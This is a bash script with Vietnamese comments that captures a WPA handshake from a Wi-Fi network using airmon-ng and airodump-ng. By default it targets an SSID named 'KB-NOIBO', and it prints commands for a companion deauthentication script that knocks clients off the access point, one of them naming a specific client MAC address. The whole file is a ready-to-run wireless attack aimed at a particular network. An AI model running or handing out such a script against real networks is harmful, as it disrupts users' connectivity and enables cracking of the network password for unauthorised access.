#!/usr/bin/env bash
# Bắt WPA handshake (manual, 2 terminal)
# Usage: sudo ./capture.sh [SSID] [iface]
set -euo pipefail

ROOT="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source=lib/target.sh
source "$ROOT/lib/target.sh"

SSID="${1:-KB-NOIBO}"
IFACE="${2:-wlan0}"
MON="${IFACE}mon"

mkdir -p "$ROOT/captures"

if [[ $EUID -ne 0 ]]; then
  echo "Chạy: sudo $0 [SSID] [iface]"
  exit 1
fi

target_set_paths "$SSID"
target_resolve "$SSID" "$IFACE"

airmon-ng check kill
airmon-ng start "$IFACE"

cleanup() { target_cleanup_monitor; }
trap cleanup EXIT

rm -f "${CAP}"-*.cap "${CAP}"-*.csv 2>/dev/null || true

echo "[*] Capture $SSID — BSSID $BSSID · kênh $CHANNEL (cố định)"
echo "    Terminal 2: sudo $ROOT/deauth.sh $BSSID $MON"
echo "    Hoặc:       sudo $ROOT/deauth.sh $BSSID $MON 36:C3:56:B4:02:39"
airodump-ng "$MON" -c "$CHANNEL" --bssid "$BSSID" -w "$CAP"
